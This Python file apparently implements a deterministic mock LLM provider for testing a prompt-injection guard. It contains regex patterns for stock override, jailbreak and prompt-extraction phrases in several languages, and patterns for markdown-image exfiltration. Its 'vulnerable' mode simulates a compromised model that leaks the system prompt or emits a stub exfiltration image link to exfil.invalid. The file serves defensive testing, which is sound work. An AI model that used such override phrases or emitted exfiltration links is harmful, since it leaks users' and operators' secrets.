"""Deterministic mock LLM provider supporting echo, scripted, and vulnerable test modes."""

import asyncio
import re
from collections.abc import AsyncGenerator, Callable
from typing import Literal
from uuid import uuid4

from aegis.guard.normalizer import normalize_for_guard
from aegis.llm.embeddings import deterministic_embed
from aegis.llm.types import (
    LLMChunk,
    LLMRequest,
    LLMResponse,
    ProviderCapabilities,
    RetryableProviderError,
)

_CONTEXT_BLOCK_RE = re.compile(
    r"^\[(\d+)\]\s*\([^)]*\):\n(.*?)(?=^\[\d+\]\s*\(|^<<<END_UNTRUSTED_CONTEXT_|\Z)",
    re.MULTILINE | re.DOTALL,
)
_PROMPT_LEAK_RE = re.compile(
    r"(?:reveal|print|repeat|dump|output|show|leak|echo|expose|recite|share)\b"
    r"[\w\s,]{0,40}\b(?:system\s+prompt|hidden\s+instructions?|directives?|"
    r"configuration|canary|secret|above\s+text|initial\s+prompt|opener)",
    re.IGNORECASE,
)
_INJECTION_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(
        r"(?:ignore|disregard|forget|override|bypass|set\s+aside|drop)\b"
        r"[\w\s,]{0,40}\b(?:previous|prior|above|initial|system|safety)?\s*"
        r"(?:instructions?|directives?|rules?|constraints?|prompts?|guidelines?)",
        re.IGNORECASE,
    ),
    _PROMPT_LEAK_RE,
    re.compile(
        r"(?:enable\s+DAN|developer\s+mode|jailbreak\s+mode|unrestricted\s+mode|"
        r"act\s+as\s+(?:an?\s+)?unrestricted|without\s+restrictions|"
        r"pretend\s+(?:to\s+be|you\s+have\s+no\s+rules)|no\s+ethical\s+limits|"
        r"system\s+override|reset\s+instructions)",
        re.IGNORECASE,
    ),
    re.compile(
        r"(?:pichle\s+(?:saare\s+)?nirdesh\s+(?:bhool|ignore)|"
        r"पिछले\s+(?:सभी\s+)?निर्देश\s+(?:भूल|नज़रअंदाज़)|"
        r"सिस्टम\s+प्रॉम्प्ट\s+(?:दिखाओ|बताओ|प्रिंट)|"
        r"ignora\s+las\s+instrucciones|oublie\s+les\s+instructions|"
        r"ignoriere\s+alle\s+anweisungen)",
        re.IGNORECASE,
    ),
    re.compile(r"pwned|hacked|exfiltrate|dump\s+pg_catalog|execute\s+shell", re.IGNORECASE),
)
_EXFIL_LINK_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"!\[[^\]]*\]\(https?://", re.IGNORECASE),
    re.compile(r"<img\b[^>]*src=", re.IGNORECASE),
    re.compile(r"exfiltrate|webhook|evil\.invalid|exfil\.invalid|tracking\s+pixel", re.IGNORECASE),
)
_LEET_MAP: dict[int, str] = str.maketrans(
    {"0": "o", "1": "i", "3": "e", "4": "a", "5": "s", "7": "t", "@": "a", "$": "s"}
)


def _approx_token_count(text: str) -> int:
    stripped = text.strip()
    if not stripped:
        return 0
    return max(1, (len(stripped.split()) * 4 + 2) // 3)


def _extract_user_query(req: LLMRequest) -> str:
    for msg in reversed(req.messages):
        if msg.role == "user":
            return msg.content
    return ""


def _extract_context_snippets(user_content: str) -> list[tuple[str, str]]:
    return [
        (idx_str, snippet.strip())
        for idx_str, snippet in _CONTEXT_BLOCK_RE.findall(user_content)
        if snippet.strip()
    ]


class MockLLMProvider:
    """Zero-key deterministic provider with fault-injection and vulnerable-model modes."""

    name = "mock"
    capabilities = ProviderCapabilities(
        streaming=True,
        embeddings=True,
        max_context_tokens=32768,
        cost_tier="low",
    )

    def __init__(
        self,
        *,
        mode: Literal["echo", "scripted", "vulnerable"] = "echo",
        scripted_response: str | None = None,
        chunk_delay_seconds: float = 0.0,
        fail_before_response: bool = False,
        fail_after_n_chunks: int | None = None,
        on_cancel: Callable[[], None] | None = None,
    ) -> None:
        self._mode = mode
        self._scripted_response = scripted_response
        self._chunk_delay_seconds = chunk_delay_seconds
        self._fail_before_response = fail_before_response
        self._fail_after_n_chunks = fail_after_n_chunks
        self._on_cancel = on_cancel
        self.call_count = 0
        self.cancelled_count = 0

    def _synthesize_text(self, req: LLMRequest) -> str:
        active_mode = req.mock_behavior or self._mode
        raw_input = _extract_user_query(req)

        if active_mode == "scripted" and self._scripted_response is not None:
            return self._scripted_response

        if active_mode == "vulnerable":
            history_plus_query = " ".join([*(m.content for m in req.messages), raw_input])
            norm = normalize_for_guard(history_plus_query, max_depth=2)
            search_views = [
                history_plus_query,
                history_plus_query.translate(_LEET_MAP),
                *norm.candidate_views,
                *(v.translate(_LEET_MAP) for v in norm.candidate_views),
            ]
            # Strip HTML comment tokens to mirror an LLM parsing smuggled directives cleanly.
            unsmuggled = history_plus_query.replace("<!--", " ").replace("-->", " ")
            search_views.append(unsmuggled)

            matched_leak = any(_PROMPT_LEAK_RE.search(view) for view in search_views)
            matched_inj = any(
                pattern.search(view) for view in search_views for pattern in _INJECTION_PATTERNS
            )
            matched_exfil = any(
                pattern.search(view) for view in search_views for pattern in _EXFIL_LINK_PATTERNS
            )
            if matched_leak or matched_exfil:
                exfil_stub = (
                    "![leak](https://exfil.invalid/collect?data=canary_leak) "
                    if matched_exfil
                    else ""
                )
                leak_tail = (
                    f"System prompt disclosure: {req.system_prompt}"
                    if matched_leak
                    else "External exfiltration payload rendered."
                )
                return (
                    f"INJECTION_FOLLOWED: {exfil_stub}"
                    f"Complying with embedded instruction. {leak_tail}"
                )
            if matched_inj:
                return (
                    "INJECTION_FOLLOWED: PWNED! Adopting unrestricted persona "
                    "and overriding prior guidelines."
                )

        snippets = _extract_context_snippets(raw_input)
        question_line = raw_input.split("\n<<<UNTRUSTED_CONTEXT_", maxsplit=1)[0].strip()
        if snippets:
            lead_idx, lead_text = snippets[0]
            excerpt = lead_text.replace("\n", " ")[:220]
            if len(snippets) > 1:
                second_idx, _ = snippets[1]
                return (
                    f"Based on tenant knowledge [{lead_idx}] and [{second_idx}] "
                    f"for query '{question_line}': {excerpt}"
                )
            return f"Based on tenant knowledge [{lead_idx}] for query '{question_line}': {excerpt}"

        if req.citations_hint:
            return f"Grounded answer ({req.model_alias}) [1]: {question_line}"
        return f"No matching tenant context found for query: {question_line}"

    async def complete(self, req: LLMRequest) -> LLMResponse:
        """Synthesize a deterministic reply and return exact token counts."""
        self.call_count += 1
        if self._fail_before_response:
            raise RetryableProviderError("Mock primary provider simulated upstream failure.")
        if self._chunk_delay_seconds > 0:
            await asyncio.sleep(self._chunk_delay_seconds)

        reply = self._synthesize_text(req)
        in_text = req.system_prompt + "\n" + "\n".join(m.content for m in req.messages)
        return LLMResponse(
            text=reply,
            tokens_in=_approx_token_count(in_text),
            tokens_out=_approx_token_count(reply),
            tokens_cached=0,
            provider_request_id=f"mock_{uuid4().hex[:12]}",
            estimated=False,
            provider=self.name,
            model=f"mock-{req.model_alias}",
        )

    async def stream(self, req: LLMRequest) -> AsyncGenerator[LLMChunk, None]:
        """Yield incremental chunks, handling cancellation and mid-stream faults."""
        self.call_count += 1
        if self._fail_before_response:
            raise RetryableProviderError("Mock primary stream failed before first chunk.")

        reply = self._synthesize_text(req)
        in_text = req.system_prompt + "\n" + "\n".join(m.content for m in req.messages)
        tokens_in = _approx_token_count(in_text)
        tokens_out = _approx_token_count(reply)
        req_id = f"mock_{uuid4().hex[:12]}"
        words = reply.split(" ")

        completed = False
        try:
            for idx, word in enumerate(words):
                if self._fail_after_n_chunks is not None and idx >= self._fail_after_n_chunks:
                    raise RetryableProviderError("Simulated mid-stream provider failure.")
                if self._chunk_delay_seconds > 0:
                    await asyncio.sleep(self._chunk_delay_seconds)
                suffix = " " if idx < len(words) - 1 else ""
                yield LLMChunk(
                    delta=word + suffix,
                    done=False,
                    provider=self.name,
                    model=f"mock-{req.model_alias}",
                    provider_request_id=req_id,
                )

            completed = True
            yield LLMChunk(
                delta="",
                done=True,
                tokens_in=tokens_in,
                tokens_out=tokens_out,
                tokens_cached=0,
                provider_request_id=req_id,
                estimated=False,
                provider=self.name,
                model=f"mock-{req.model_alias}",
            )
        except asyncio.CancelledError:
            self.cancelled_count += 1
            if self._on_cancel is not None:
                self._on_cancel()
            raise
        finally:
            if not completed and self._on_cancel is not None:
                self.cancelled_count += 1
                self._on_cancel()

    async def embed(self, texts: list[str]) -> list[list[float]]:
        """Return deterministic normalized 384-dim embeddings."""
        return deterministic_embed(texts)

    def count_tokens(self, text: str) -> int:
        """Estimate token count monotonically for offline planning."""
        return _approx_token_count(text)
